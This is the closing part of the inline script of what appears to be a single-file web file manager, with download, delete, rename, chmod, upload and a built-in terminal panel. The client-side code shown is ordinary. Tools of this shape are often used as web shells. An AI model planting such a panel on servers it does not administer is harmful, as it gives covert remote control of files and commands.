  if(act==='dl'){location.href='?a=dl&p='+encodeURIComponent(P+'/'+name);return;}
  openModal(act==='del'?'del':(act==='ren'?'ren':'chmod'), name);
});

/* filter */
q('#filter').addEventListener('input',function(){
  var v=this.value.toLowerCase();
  Array.prototype.forEach.call(document.querySelectorAll('#grid tbody tr[data-name]'),function(tr){
    tr.style.display = tr.getAttribute('data-name').toLowerCase().indexOf(v)>=0 ? '' : 'none';
  });
});

/* theme */
q('#themebtn').onclick=function(){
  var d=document.documentElement, n=d.getAttribute('data-theme')==='night'?'light':'night';
  d.setAttribute('data-theme',n);
  document.cookie='kfm_theme='+n+';path=/;max-age=31536000';
};

/* terminal */
function openTerm(){q('#term').classList.add('on');setTimeout(function(){var i=q('#terminput');if(i)i.focus();var t=q('#tout');t.scrollTop=t.scrollHeight;},40);}
q('#termbtn').onclick=openTerm;
q('#termclose').onclick=function(){q('#term').classList.remove('on')};
if(TERM_OPEN) openTerm();
q('#tout') && (q('#tout').scrollTop=q('#tout').scrollHeight);

/* upload */
var fileInput=null;
q('#uploadbtn').onclick=function(){
  if(!fileInput){fileInput=document.createElement('input');fileInput.type='file';fileInput.multiple=true;
    fileInput.onchange=function(){
      var files=Array.prototype.slice.call(fileInput.files); if(!files.length)return;
      var fd=new FormData(); fd.append('do','upload'); fd.append('p',P);
      files.forEach(function(f){fd.append('files[]',f,f.name)});
      var bar=q('#upbar'), fill=q('#upfill'), txt=q('#uptext');
      bar.classList.add('on'); fill.style.width='0%'; txt.textContent='0%';
      var x=new XMLHttpRequest(); x.open('POST',location.pathname);
      x.upload.onprogress=function(ev){if(ev.lengthComputable){var p=Math.round(ev.loaded/ev.total*100);fill.style.width=p+'%';txt.textContent=p+'%';}};
      x.onload=function(){location.reload()};
      x.onerror=function(){txt.textContent='upload failed';};
      x.send(fd);
    };
  }
  fileInput.value=''; fileInput.click();
};
</script>
</body></html>
